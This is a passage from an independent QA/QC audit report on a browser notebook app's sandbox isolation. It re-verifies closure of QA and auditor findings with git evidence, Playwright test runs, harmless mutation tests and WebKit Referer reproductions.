exact for non-document-replacing navigation responses"*). **No inaccurate statement remains live.**
The hits inside `docs/audit/` are QA's own historical finding text (§4/§5) and the §14
re-verification, which are the historical record and are intentionally left unchanged.

### 15.6 The §1.1 `console.table` correction

**Record §1.1 (line 36) now reads — verified against QA's own §5.11 evidence:**

| element of the required agreement | present in the corrected §1.1 row | QA evidence |
| --- | --- | --- |
| the old `safeString(...)` could **never** swallow an argument-evaluation throw | ✔ "the original `safeString(_JSON_stringify(arg, null, 2))` could **never** swallow a stringify throw — the `TypeError` is raised while EVALUATING the argument `_JSON_stringify(arg, null, 2)`, outside `safeString`'s try/catch — so `console.table(circularObject)` already failed the run on `1eefb88`, identically to legacy" | §5.11: the byte-exact `1eefb88` app and the legacy `36865c9` app both produce `[!]` + "Converting circular structure to JSON …" / "cyclic object value", identical to the current app |
| the `bf4753c` `_String(_JSON_stringify(...))` form matches handoff §4 verbatim | ✔ "matches handoff §4 verbatim"; "the `bf4753c` change to the handoff-§4-literal `push("stdout", _String(_JSON_stringify(arg, null, 2)))`" | §5.11 |
| but is behaviourally a no-op | ✔ "is therefore **spec-conformant but behaviourally a no-op**" | §5.11: both variants raise the same TypeError, and both render `"undefined"` for a `toJSON → undefined` object |
| S3-05 cell 7 is a **regression lock**, not a discriminator | ✔ "S3-05's cell 7 is a REGRESSION LOCK (it catches a future implementation that wraps the stringify call in a swallowing handler), not a discriminator against `1eefb88`" | §5.11 |
| cell 6 is the sole discriminator | ✔ "the sole discriminating guard for the pre-QA fixes is cell 6 (verified on the byte-exact `1eefb88` app, §7.1)" | §6.2 / §14.7: `1eefb88` → S3-05 fails 4/4 at cell 6 with the prompt stuck `[*]` |

The row is also **self-labelled as a correction** ("Correction of THIS row's own earlier claim
(per QA-P2B-08 review pass and record §7.1)") and cites §7.1, so the two sections now agree.

**No remaining record text claims the old code swallowed the throw.** QA grepped the record for
`swallow`: the only two hits are (i) the corrected §1.1 row, which says it could **never** swallow
the throw, and (ii) §7.1 (line 303), whose own honest correction already reads *"`safeString(_JSON_stringify(arg, null, 2))` (the `1eefb88` code) **could never swallow** a stringify throw — the TypeError is raised while EVALUATING the argument, outside `safeString`'s try/catch"*. Both are correct and mutually consistent.

**Record §1.3 records the QA-P2B-08 resolution accurately.** QA checked each of its claims
independently:

| §1.3 claim | QA verification |
| --- | --- |
| "The application is byte-identical (blob still `df4aeb870b9f6d2ca022d9f9ae83cf7a48280d63`)" | ✔ re-derived at §15.3 (`git rev-parse HEAD:scripts/notebook-studio.html` and `git hash-object` both equal it; `git diff -- scripts/` is empty) |
| "no test assertion changed — S3-16 remains valid because it exercises the COMMITTING (document-replacing 200) navigation, where 'one request per realm' holds exactly" | ✔ §15.4 (body byte-identical, 2,454 = 2,454 bytes) and §15.4's S3-16 re-run (4/4) |
| "for non-committing responses (204/205/abort) the request can be repeated per explicit user Run" | ✔ QA's own §14.5 reproduction (2 hits across two cells, empty Referer on each, realm still functional) |
| "The S3-16 title/comment now name the COMMITTING case and point at QA-P2B-08" | ✔ verified in the current spec file |
| "the `--list` total is unchanged (382 tests in 6 files)" | ✔ re-run: 382 tests in 6 files |

### 15.7 QA-P2B-09 — the append-only cycle log still carries the superseded `console.table` phrasing (Low, informational, non-blocking)

**Where:** `docs/remediation/Notebook_Studio_Cycle_Log.md`, line 372 — the *P2-B pre-QA-review fix
batch* entry — which reads: *"… (2) console.table fidelity — restored the handoff/legacy
`_String(_JSON_stringify(arg, null, 2))` so a stringify TypeError (circular structure) propagates
and fails the cell instead of being swallowed by safeString."*

**Why it is not blocking.**
* The acceptance criterion of this re-check is about the **record**, and the record is fully correct
  (§15.6).
* A cycle log is an **append-only** batch history; the entry records what that batch *believed* it
  was fixing at the time. The correction appears in the **immediately following** entry (line 375:
  *"because safeString can never swallow an argument-evaluation throw — so the defect-2 premise was
  incorrect, the bf4753c `_String(...)` change is spec-literal but semantically a no-op, and S3-05
  cell 7 is a regression lock, not a discriminator"*) and is re-stated in the new doc-only entry
  (line 381: *"Record §1.1's stale console.table row also corrected (the original safeString(...)
  could never swallow an argument-evaluation throw; the bf4753c _String(...) change is
  spec-conformant and behaviourally a no-op; S3-05 cell 7 is a regression lock, not a discriminator
  — cell 6 is the sole discriminator)"*).
* No security statement, boundary claim or test result depends on it.

**Suggestion (optional, for the coder / auditor):** a one-clause pointer in the line-372 entry —
e.g. *"(see the S3-13/14/15 batch entry below: the defect-2 premise was incorrect — `safeString`
could never swallow an argument-evaluation throw)"* — would remove the last standalone instance of
the superseded claim without rewriting history. **QA did not make this edit** (the cycle log is the
coder's artefact and this re-check is documentation-only).

### 15.8 Finding status recap after this batch

| Finding | Status |
| --- | --- |
| **QA-P2B-01** (Medium) — self-navigation egress channel | **CLOSED** — disclosed precisely, hardened with `referrerpolicy=no-referrer` (proven effective, non-vacuous), bounded per §15.5; the count bound is now stated exactly for both cases |
| **QA-P2B-02** (Low) — floating async error-log text | **CLOSED** — `Unhandled Promise: ` restored for rejections; the `filename:lineno` snippet explicitly not carried and not claimed |
| **QA-P2B-03** (Low) — stale record counts | **CLOSED** — the 46-test-spec figures are labelled; §6 carries the current ones |
| **QA-P2B-04** (Low) — S3-12 coverage gap | **CLOSED** — strengthened and proven non-vacuous by three mutations on `%TEMP%` copies (§14.4) |
| **QA-P2B-05** (Informational) — stability flake | **OPEN (informational)** — still environmental; no assertion changed in any batch; QA's attempts 320/330 then 330/330 |
| **QA-P2B-06** (Informational) — O(messages) host error-log work | **OPEN (informational)** — pre-existing, identical on the pre-P2-B app, Phase-3 availability item |
| **QA-P2B-07** (Low) — host-side mid-run detach | **CLOSED as a documented residual** — explicitly a Phase-3 lifecycle/timeout item, not claimed fixed |
| **QA-P2B-08** (Low) — over-broad request-count bound | **CLOSED** (§15.5) |
| **QA-P2B-09** (Low, informational, new) — superseded `console.table` phrasing in one append-only cycle-log entry | **OPEN (non-blocking)** (§15.7) |

### 15.9 Evidence summary for this re-check

| Check | Command | QA result |
| --- | --- | --- |
| Diff scope | `git diff --stat 23733c9..37ea234` | 5 files: handoff, trust model, implementation record, cycle log, `tests/phase2b-js-isolation.spec.js` |
| Application unchanged | `git diff 23733c9..37ea234 -- scripts/` | **EMPTY** |
| S3-16 body unchanged | mechanical comparison of the two revisions | **byte-identical, 2,454 = 2,454 bytes**; exactly **1** of 17 test titles changed |
| S3-16 re-run | `npx playwright test tests/phase2b-js-isolation.spec.js --grep "S3-16" --project=chromium --project=firefox --reporter=list` | **4 passed / 0 failed** (chromium @file 914 ms, chromium @http 1.0 s, firefox @http 2.5 s, firefox @file 2.7 s) |
| Test inventory | `npx playwright test --list` | **382 tests in 6 files** |
| Diff check | `git diff --check` (working tree) and `git diff --check 23733c9..37ea234 -- scripts/ tests/ playwright.config.js package.json .github` | exit 0 (clean) |
| Identity | `git rev-parse HEAD` / app blob / `git hash-object` / SHA-256 / bytes / CRLF+LF / lines | HEAD `37ea234f2e23b942d2293e3e05a996781c375f6d`; app blob `df4aeb870b9f6d2ca022d9f9ae83cf7a48280d63`; SHA-256 `A5CE0B98AB56A94A2B7F3218B91CB3EBFCC42D1F9EB7627BA2DB47F9FB772225`; 192,430 bytes; 4,872 CRLF pairs / 0 bare LF / 0 bare CR; LF-normalized 187,558 bytes / `57c28954cf5e9577dffe3e7691b1e8137ed3d630496f2c657366219cff191941`; 4,547 lines (4,546 non-blank) |
| Unchanged in this batch | `tests/helpers.js`, pinned plan, `tests/fixtures/`, all prior audit reports | `git diff --stat` over those paths → **empty** |

### 15.10 What this re-check did **not** cover (explicit)

* The whole matrix was **not** re-run for this batch — the application is byte-identical and the
  only test change is a title string and a comment, so the §14.7 evidence (P2-B 66/66, P2-A 82/82,
  full matrix 382/382, stability 320/330 → 330/330, rollback 2/2) still applies unchanged. Only
  **S3-16 itself** was re-run (4/4), as instructed.
* The negative controls were **not** re-run for this batch (no assertion changed); §14.7's
  classifications — 54 failed / 12 passed on the byte-exact `36865c9` (pre-green S3-05/S3-11/S3-17)
  and 4/4 failure at cell 6 on the byte-exact `1eefb88` — still apply.
* WebKit / any browser outside Chromium 159 / Firefox 159; the real `sql.js` / Pyodide paths; CDN
  availability; the native OS pickers — all still **blocked**, exactly as in §14.9.
* The auditor's decision and **G2** — `docs/audit/Notebook_Studio_Phase2B_Auditor_Decision.md` is
  still outstanding; **QA does not declare P2-B or G2**.
* QA did **not** modify the application, the tests, `tests/helpers.js`, the handoff, the trust model,
  the implementation record, the cycle log, the pinned plan, `tests/fixtures/rollback-baseline.html`
  or any prior audit/QA report. The only change committed by QA is **this append**. Nothing was
  pushed, merged, reset, cleaned, stashed or switched.

### 15.11 Repository state after this re-check

* Branch: `wp/phase1` (unchanged; nothing pushed, merged, reset, cleaned, stashed or switched).
* Application blob unchanged: `df4aeb870b9f6d2ca022d9f9ae83cf7a48280d63`.
* QA commit on top of `37ea234`: **this report append only**
  (`docs/audit/Notebook_Studio_Phase2B_QAQC.md`, §15 appended; §§1–14 untouched).
* Temporary diagnostic scripts lived **outside** the repository (`%TEMP%\nb-qa-*.mjs`) and are not
  part of the commit; `git status --porcelain` is empty apart from this file.

### 15.12 QA-P2B-09 closed (`f16e4c4`)

**QA-P2B-09 is CLOSED.** The last open item from this re-check — the stale clause in the append-only
cycle log's *P2-B pre-QA-review fix batch* entry — has been corrected by the coder's documentation-only
commit `f16e4c4` on top of QA's `d10cc17`.

**The exact clause corrected.** The entry's item (2) previously read *"restored the handoff/legacy
`_String(_JSON_stringify(arg, null, 2))` so a stringify TypeError (circular structure) propagates and
fails the cell **instead of being swallowed by safeString**"* — a claim about the *old* code that QA
had already disproved in §5.11. It now reads:

> *"restored the handoff/legacy `_String(_JSON_stringify(arg, null, 2))` (the stringify TypeError
> propagates and fails the cell **in both the old and new forms** — the throw happens while evaluating
> the argument, **outside any try/catch**; the change is **spec-literal, not behavioral** — see the
> correction note below and record §7.1)"*

The entry's opening clause was also changed from *"Two **defects** from the pre-QA review of
`1eefb88` fixed"* to *"Two **findings** from the pre-QA review of `1eefb88` **addressed**"* — which
matches the substance (one finding was a real blocking hang; the other was a spec-literal change with
no behavioural effect).

**Consistency with QA's §15.6 / §5.11 and record §7.1 — confirmed.** The corrected text asserts
exactly what QA measured on the byte-exact `1eefb88` and `36865c9` apps: the `TypeError` is raised
while *evaluating* the argument `_JSON_stringify(arg, null, 2)`, outside `safeString`'s try/catch, so
`console.table(circularObject)` already failed the run in the old form exactly as in the new one and
as in legacy; and the `bf4753c` `_String(_JSON_stringify(arg, null, 2))` form is **spec-literal
(handoff §4 verbatim) but behaviourally a no-op**. **No remaining cycle-log clause claims the old
`safeString(...)` swallowed a throw:** `grep` for *"instead of being swallowed"* returns **0**
occurrences, and the only two remaining `swallow` mentions are the correct ones — the S3-13/14/15
batch entry (*"because safeString **can never** swallow an argument-evaluation throw"*) and the
doc-only-correction entry (*"the original `safeString(...)` **could never** swallow an
argument-evaluation throw"*).

**Scope — documentation only, nothing else moved.** `git diff d10cc17..f16e4c4 --name-only` lists
exactly **one** file, `docs/remediation/Notebook_Studio_Cycle_Log.md`; `git diff --numstat` reports
**1 insertion / 1 deletion** (the entry is a single physical line). `git diff d10cc17..f16e4c4 --
scripts/ tests/` is **empty**, so the application **and** every test are untouched; the application
blob is still **`df4aeb870b9f6d2ca022d9f9ae83cf7a48280d63`** (= `git hash-object` of the working
tree; SHA-256 `A5CE0B98AB56A94A2B7F3218B91CB3EBFCC42D1F9EB7627BA2DB47F9FB772225`, 192,430 bytes,
4,547 lines), i.e. identical to `c6b1936`, `23733c9`, `37ea234` and `f16e4c4`. `git diff --check` is
clean for both the working tree and the batch. **No test re-run was required** (documentation-only:
no assertion, no title, no harness behaviour and no identity can have changed), and QA ran none.

**The overall §15 verdict remains PASS.** With QA-P2B-09 closed, **every finding opened by this QA
review is now closed**: QA-P2B-01, -02, -03, -04, -07 and -08 are closed (§14.3, §15.5), and
QA-P2B-09 is closed by this paragraph. Only the two explicitly **informational** items remain open
and unchanged in kind — **QA-P2B-05** (the environmental CDN boot-budget stability flake; no
assertion was changed in any batch) and **QA-P2B-06** (the pre-existing O(messages) host-side
error-log work, identical on the pre-P2-B app, a Phase-3 availability item). Neither is a security
boundary.

**P2-B and G2 remain the independent auditor's decision.** QA has not created
`docs/audit/Notebook_Studio_Phase2B_Auditor_Decision.md` and does not declare G2. This paragraph is a
documentation-only append to QA's own report; the application, the tests, `tests/helpers.js`, the
handoff, the trust model, the implementation record, the cycle log, the pinned plan,
`tests/fixtures/` and all prior reports are untouched, and nothing was pushed, merged, reset,
cleaned, stashed or switched.

---

## 16. Auditor-findings remediation re-check — AUD-P2B-01…06 (December 2, 2026)

Reviewer: QA/QC (independent). Subject: coder remediation commit `0491515` on top of the independent
auditor's decision commit `a61ee02` (`docs/audit/Notebook_Studio_Phase2B_Auditor_Decision.md`:
P2-B **APPROVE WITH FINDINGS**, Gate **G2 DECLARED** for the committed matrix). Binding spec:
`docs/remediation/Notebook_Studio_Phase2B_Handoff.md`. Trust contract:
`docs/security/Notebook_Studio_Trust_Model.md`. Nothing was pushed, merged, reset, cleaned, stashed
or switched; the application was **not** edited by QA.

### 16.1 Verdict

**All six auditor findings are CLOSED. No new finding.**

| Auditor finding | Severity | QA verdict |
| --- | --- | --- |
| **AUD-P2B-01** — stale trust-model status/coverage strings | Low (docs) | **CLOSED** |
| **AUD-P2B-02** — S3-12 did not ban the bare `Function(...)` call form | Low (test) | **CLOSED** — non-vacuity re-proven by QA |
| **AUD-P2B-03** — stability `expectNone` noise sub-class unrecorded | Informational | **CLOSED** |
| **AUD-P2B-04** — second, cell-reachable "run pending until reload" vector unnamed | Informational | **CLOSED** — accuracy re-verified by QA's own probes |
| **AUD-P2B-05** — WebKit 27.2 supplementary results / no-Referer claim scoping | Informational | **CLOSED** — independently reproduced by QA |
| **AUD-P2B-06** — duplicate `### 15.1` heading in QA's report | Informational | **CLOSED** — renumbered by QA in this pass |

QA's own standing findings remain as recorded in §15.8/§15.12 (QA-P2B-01…-04, -07…-09 closed;
**QA-P2B-05** and **QA-P2B-06** open and informational — the environmental CDN boot-budget flake and
the pre-existing O(messages) host-side error-log work).

### 16.2 Diff scope and identity (re-derived)

`git diff --stat a61ee02..0491515` lists exactly **four** files:

| File | Change |
| --- | --- |
| `docs/security/Notebook_Studio_Trust_Model.md` | status/coverage refresh (AUD-P2B-01), the cell-reachable sabotage vector in §4 (AUD-P2B-04), the WebKit 27.2 prerequisite bullet in §4 (AUD-P2B-05) |
| `docs/remediation/Notebook_Studio_Phase2B_Implementation_Record.md` | §1 register line, the new **§1.4**, §6 stability-table label, §6.1 noise sub-class, §9 residual bullets (AUD-P2B-04/-05), §10 |
| `docs/remediation/Notebook_Studio_Cycle_Log.md` | one new batch entry |
| `tests/phase2b-js-isolation.spec.js` | **7 added lines** — the AUD-P2B-02 S3-12 assertions only |

* **`git diff a61ee02..0491515 -- scripts/` is EMPTY.**
* **The spec diff removes nothing** (`git diff --numstat` = **7 / 0**): no existing assertion was
  changed, reworded or deleted; the addition sits after the existing `new Function(` / `eval(` /
  string-timer checks and before the CSP-string check.
* `notebook_studio_remediation_plan.md`, `tests/fixtures/`, every prior audit report and **the
  auditor decision itself** are untouched by this batch (`git diff --stat` over those paths is
  empty).
* Application identity: `git rev-parse HEAD:scripts/notebook-studio.html` =
  `git hash-object scripts/notebook-studio.html` = **`df4aeb870b9f6d2ca022d9f9ae83cf7a48280d63`**;
  SHA-256 `A5CE0B98AB56A94A2B7F3218B91CB3EBFCC42D1F9EB7627BA2DB47F9FB772225`; **192,430** bytes;
  **4,547** lines. `git diff --check` clean (working tree and batch).

### 16.3 AUD-P2B-01 — trust-model status and coverage (CLOSED)

The live status strings are corrected. The trust model line 3 now reads:

> "Status: **P2-B implemented; independent QA PASS; independent auditor decision recorded and Gate G2
> declared for the committed Chromium + Firefox matrix**
> (`docs/audit/Notebook_Studio_Phase2B_Auditor_Decision.md`; …)"

and the coverage sentence now reads "…`tests/phase2b-js-isolation.spec.js` (S3-01..S3-17; **66 tests
— 33 per browser**) on Chromium + Firefox, `file://` + loopback HTTP. **QA passed and the independent
auditor declared Gate G2 for the committed Chromium + Firefox matrix** (`file://` + loopback HTTP);
**no security claim is made outside that matrix**."

**QA verification:**
* the trust model contains **neither** "pending QA/audit" **nor** "G2 is not declared" any more;
* the coverage string matches the committed spec exactly (QA re-ran the spec: 66 tests, 33 per
  browser — §16.7) and matches the auditor's §4 A row;
* the status is **accurate and correctly scoped**: it claims QA PASS (true — §§1, 14, 15) and the
  auditor's G2 declaration **for the committed Chromium + Firefox matrix** only, with an explicit
  "no security claim is made outside that matrix" — it does **not** overclaim WebKit, other origins,
  or the real engine runtimes;
* the record's §1 register line now reads "Rows S3-01..S3-12 per handoff §9 (**the batch's required
  minimum; the current inventory is S3-01..S3-17 — see §5** …)", and record §10 now reads "G2 was NOT
  declared by the coder; the independent auditor declared Gate G2 for the committed Chromium + Firefox
  matrix with the P2-B decision (`a61ee02`)" — consistent with the trust model and with the auditor's
  decision.

**Stale-string sweep.** QA grepped the editable documents for "pending QA/audit", "G2 (is|NOT)
declared" and "S3-01..S3-12". **Every remaining hit is intentionally historical text**, not a live
status claim:

| Location | Nature |
| --- | --- |
| cycle log lines 366, 369, 372, 375, 378, 381 | per-batch history ("G2 NOT declared" *by the coder at that time*) |
| handoff line 5 | the handoff's own starting-point description ("`36865c9` … **G2 not declared**") |
| handoff §10 item 1 | the original instruction the coder was given ("mark N01 'P2-B implemented, pending QA/audit'") — the amendment mechanism is §14, which now carries the correction |
| record line 401 (§10) | historical, and it **cross-references** the current state: "(its status line now reflects the completed QA/audit state — see AUD-P2B-01 in §1.4)" |
| record line 22 (§1) | historical ("Rows S3-01..S3-12 per handoff §9") **plus** the live pointer to the current inventory |

**No live stale string remains.** (Two cosmetic observations, no action required: the trust model
§4 now carries two adjacent WebKit bullets — the new AUD-P2B-05 one and the pre-existing "No WebKit
coverage (outside the committed matrix); real Pyodide/matplotlib remain blocked as in P2-A" — which is
redundant but not contradictory; and record §10 still reads "QA/QC report and independent auditor
decision: NOT created by the coder (their job)", which remains true as an authorship statement but
now reads oddly beside the two existing reports.)

### 16.4 AUD-P2B-02 — the bare `Function(...)` ban in S3-12 (CLOSED, non-vacuity re-proven by QA)

The added assertions (spec lines 1055–1060):

```js
const fnCallCount = (src.match(/\bFunction\s*\(/g) || []).length;
const newFnCallCount = (src.match(/\bnew\s+Function\s*\(/g) || []).length;
expect(fnCallCount).toBe(newFnCallCount);
expect(fnCallCount).toBe(1);
```

**QA's own mutation proof** (mutant copies in `%TEMP%` only; the repository app was never modified
and its blob was re-verified `df4aeb87…` after **every** run; the copies were deleted afterwards).
Each mutant was inserted into a **comment-free host code path placed before
`async function executeJavaScript`** — i.e. *outside* the `executeJavaScript`…`executeHtml` slice
the pre-existing assertions cover — so that only the intended assertion can catch it:

| mutant | injected code | S3-12 result (chromium + firefox) | assertion that caught it |
| --- | --- | --- | --- |
| **A** (the AUD-P2B-02 case) | `function _qaMutantBareFunction() { return Function('return 1')(); }` | **2 failed** (both browsers) | **the NEW assertion** — `spec.js:1060` `expect(fnCallCount).toBe(newFnCallCount)` → Expected **1**, Received **2** |
| **B** | `function _qaMutantNewFunction() { return new Function('return 1')(); }` | **2 failed** (both browsers) | the existing `spec.js:1048` `expect(nfIndices.length).toBe(1)` → Expected 1, Received 2 |
| **C** | `function _qaMutantEval() { return eval('1+1'); }` | **2 failed** (both browsers) | the existing `spec.js:1052` `expect(src.includes('eval(')).toBe(false)` → Expected false, Received true |

Mutant **A** is the gap the auditor identified and it is now caught **only** by the new assertion —
i.e. the hardening is genuinely non-vacuous, not shadowed by a pre-existing check. **S3-12 on the real
app: 2 passed / 0 failed** (chromium 13 ms, firefox 17 ms).

### 16.5 AUD-P2B-03 — the `expectNone` noise sub-class (CLOSED)

Record §6.1 now records, in the auditor's words and with QA's discipline: under a CDN stall at high
parallelism, `trackErrors().expectNone()` can fire on **Firefox browser network-noise strings**
("Cross-Origin Request Blocked", "downloadable font: download failed") **after** the row's isolation
assertions have already passed; **zero value mismatches** occurred anywhere; the substring
allowlists intentionally do not cover these browser-noise strings (QA-P2A-07 discipline) — **no
assertion or allowlist change**; a CDN-health preflight is a future harness improvement. The §6
stability row is now labelled a **clean-run figure** ("330 passed, 0 failed (clean-run figure;
attempts 1–2 were 329/330 and 320/330 wait/noise-only — see §6.1)").

**Cross-check against the auditor's §4 G–J and QA's own §14.7 — consistent:**

| source | attempt 1 | attempt 2 | attempt 3 |
| --- | --- | --- | --- |
| auditor §4 G/H/J | 329/330 (1 wait-only) | 320/330 (8 wait-only + 2 `expectNone` noise) | 330/330 (clean) |
| QA §14.7 | **320/330** (9 `waitForApp` boot-selector timeouts + 1 prompt-poll timeout — **wait-only, 0 value mismatches**) | **330/330** | — |

Both machines produce the same class (waits + browser noise, never a boundary mismatch), and the
record now states the per-attempt figures instead of a bare "330/330". **CLOSED** — the finding was
about *honesty of the label*, and the label is now honest.

### 16.6 AUD-P2B-04 — the second, cell-reachable pending-run vector (CLOSED; accuracy re-verified by QA)

Record §9 and trust model §4 now name it: a cell can sabotage its own realm (e.g. by patching
`Promise.prototype.then`) so its own and later runs never post a result and the prompts stay `[*]`
until reload — inside the already-disclosed in-realm interference residual (handoff §7 item 9); the
host stays responsive, there is **no host fallback**, other cell languages work, and a reload
restores a clean realm; it is a **Phase 3 lifecycle/timeout item DISTINCT from the host-side detach
row (QA-P2B-07)**; **no fix is claimed**.

**QA's own reproduction (Chromium **and** Firefox, fresh contexts, the committed app):**

| observation | chromium | firefox |
| --- | --- | --- |
| the sabotage cell's own run | prompt **`[*]`**, output empty (12 s) | prompt **`[*]`**, output empty (12 s) |
| a **later** JS run (realm still broken) | prompt **`[*]`**, output empty | prompt **`[*]`**, output empty |
| host responsive | 3 cells, title intact, 1 runner frame, `evaluate` in **3 ms** | 3 cells, title intact, 1 runner frame, `evaluate` in **4 ms** |
| another language still works | JSON cell → `[1]` "✓ Valid JSON … `{"a": 1}`" | same |
| error log | empty (no entries) | empty |
| after a **reload** | JS run → `[2]` "Out: SECOND-JS-RUN" | same |

→ **The documented behaviour is accurate and does not overclaim**: the vector is cell-reachable, the
blast radius is bounded exactly as stated (host responsive, no host fallback, other languages work,
reload restores), and it is correctly placed inside the pre-existing in-realm-interference residual
rather than presented as a new boundary break. **CLOSED.**

### 16.7 AUD-P2B-05 — WebKit scoping and the no-Referer claim (CLOSED; independently reproduced by QA)

Trust model §4 and record §9 now state that **WebKit is outside the committed matrix**, that the
auditor's supplementary **WebKit 27.2** run "passed every isolation boundary but did NOT honor
`referrerpolicy` for a sandbox frame's self-navigation (the app URL appeared as Referer) and
degraded a sandbox-document floating `throw` to `Script error.`", that these are **entry
PREREQUISITES** if WebKit is ever added (a navigation-interception or blob-runner mitigation and an
S3-17 expectation split) — **not claims of coverage** — and that the committed-matrix
`referrerpolicy=no-referrer` guarantee is **scoped to Chromium + Firefox, where S3-16 verifies it**.

**QA independently reproduced both WebKit facts** (WebKit **27.2** is installed in this environment):

| probe | QA result in WebKit 27.2 | auditor's claim |
| --- | --- | --- |
| isolation spot-check (`typeof parent.document` from a cell) | **`"blocked"`** (SecurityError) — the opaque origin holds | "passed every isolation boundary" ✔ |
| sandbox-document floating `throw` → error-log row | **`System / "Script error."`** | "degraded … to `Script error.`" ✔ |
| the runner frame's `referrerpolicy` attribute | `"no-referrer"` (the app sets it) | — |
| the Referer on the S3-16-style self-navigation | **`"http://127.0.0.1:55622/scripts/notebook-studio.html"`** — the app URL **leaks** | "did NOT honor `referrerpolicy` for a sandbox frame's self-navigation (the app URL appeared as Referer)" ✔ |
| the navigation itself | still **fail-closed** ("JavaScript sandbox was terminated; reload the page") | ✔ |

**The Chromium + Firefox claim is not weakened** — the trust model still states the no-Referer
guarantee in the committed matrix ("verified: the harness records the Referer when a policy does not
suppress it, and records none from the runner frame on both browsers") and WebKit is **not** claimed
as supported anywhere. **CLOSED**, and the remediation's framing (prerequisites, not coverage) is
exactly right.

### 16.8 AUD-P2B-06 — duplicate `### 15.1` heading (CLOSED by QA in this pass)

QA's report had two `### 15.1` headings: `### 15.1 Verdict` (line 1038) and
`### 15.1 QA-P2B-09 closed (`f16e4c4`)` (line 1279). The **later** one is renumbered by QA to
**`### 15.12 QA-P2B-09 closed (`f16e4c4`)`**, which is the **only** edit QA made inside existing
content (`git diff --numstat` = **1 / 1**, a single heading line). The heading sequence is now
unambiguous: 15.1 Verdict, 15.2 … 15.11, **15.12 QA-P2B-09 closed**. **CLOSED.**

### 16.9 Evidence re-run by QA for this batch

| Check | Command | QA result |
| --- | --- | --- |
| S3-12 only | `npx playwright test tests/phase2b-js-isolation.spec.js --grep "S3-12" --project=chromium --project=firefox --reporter=list` | **2 passed / 0 failed** (chromium 13 ms, firefox 17 ms) |
| P2-B spec | `npx playwright test tests/phase2b-js-isolation.spec.js --project=chromium --project=firefox --reporter=list` | **66 passed / 0 failed** — chromium **33** (16 @file + 16 @http + S3-12), firefox **33** (same split); 31.9 s |
| Test inventory | `npx playwright test --list` | **382 tests in 6 files** |
| Inline script syntax | `node tests/check-inline-syntax.mjs` | **OK** — `inline script 1: OK (149,248 chars)` |
| Syntax check of the checker | `node --check tests/check-inline-syntax.mjs` | exit 0 |
| Diff check | `git diff --check` (working tree) and `git diff --check a61ee02..0491515` | exit 0 (clean) |
| Identity | `git rev-parse HEAD` / app blob / `git hash-object` / SHA-256 / bytes / lines | HEAD `0491515`; app blob **`df4aeb870b9f6d2ca022d9f9ae83cf7a48280d63`**; SHA-256 `A5CE0B98AB56A94A2B7F3218B91CB3EBFCC42D1F9EB7627BA2DB47F9FB772225`; **192,430** bytes; **4,547** lines |
| Unchanged by this batch | plan, `tests/fixtures/`, all prior audit reports, the auditor decision | `git diff --stat` → **empty** |

### 16.10 What this re-verification did **not** cover (explicit)

* The **full 382-test matrix, the P2-A specs, the rollback spec and the stability ×5 run were not
  re-run** for this batch: the application is byte-identical and the only test change is **one added
  static assertion** (7 added lines, 0 removed), so §14.7's evidence (P2-B 66/66, P2-A 82/82, full
  matrix 382/382, stability 320/330 → 330/330, rollback 2/2) and the auditor's §4 A–J still apply.
  QA re-ran the P2-B spec (66/66) and S3-12 (2/2) as instructed.
* The **negative controls were not re-run** for this batch (no assertion changed); §14.7's
  classifications — 54 failed / 12 passed on the byte-exact `36865c9` (pre-green S3-05/S3-11/S3-17)
  and 4/4 failure at cell 6 on the byte-exact `1eefb88` — stand. (Note: the auditor ran the controls
  independently — §3 — and they matched.)
* The **real `sql.js` / Pyodide** paths, the **native OS pickers** and **CDN availability** remain
  **blocked** (unchanged from §11/§14.9).
* The **WebKit** result is a **supplementary, out-of-matrix** observation QA reproduced to check the
  auditor's specific claims; it is **not** a coverage claim and no WebKit support is asserted.
* QA did **not** modify the application, the tests, `tests/helpers.js`, the handoff, the trust model,
  the implementation record, the cycle log, the pinned plan, `tests/fixtures/`, the auditor decision
  or any prior report. The only changes committed by QA are this **§16 append** and the **one-line
  `15.1` → `15.12` renumber** of QA's own report. Nothing was pushed, merged, reset, cleaned, stashed
  or switched.

### 16.11 Repository state after this re-verification

* Branch: `wp/phase1` (unchanged; nothing pushed, merged, reset, cleaned, stashed or switched).
* Application blob unchanged: `df4aeb870b9f6d2ca022d9f9ae83cf7a48280d63`.
* QA commit on top of `0491515`: **this report only** — `docs/audit/Notebook_Studio_Phase2B_QAQC.md`
  (§16 appended; §§1–15 unchanged except the single `15.1` → `15.12` heading renumber that closes
  AUD-P2B-06).
* Temporary diagnostic scripts and the three S3-12 mutant copies lived **outside** the repository
  (`%TEMP%\nb-qa-*.mjs`, `%TEMP%\nb-qa-aud-*.html`) and were deleted; the repository app blob was
  re-verified `df4aeb87…` after every mutant run, and `git status --porcelain` is empty apart from
  this file.
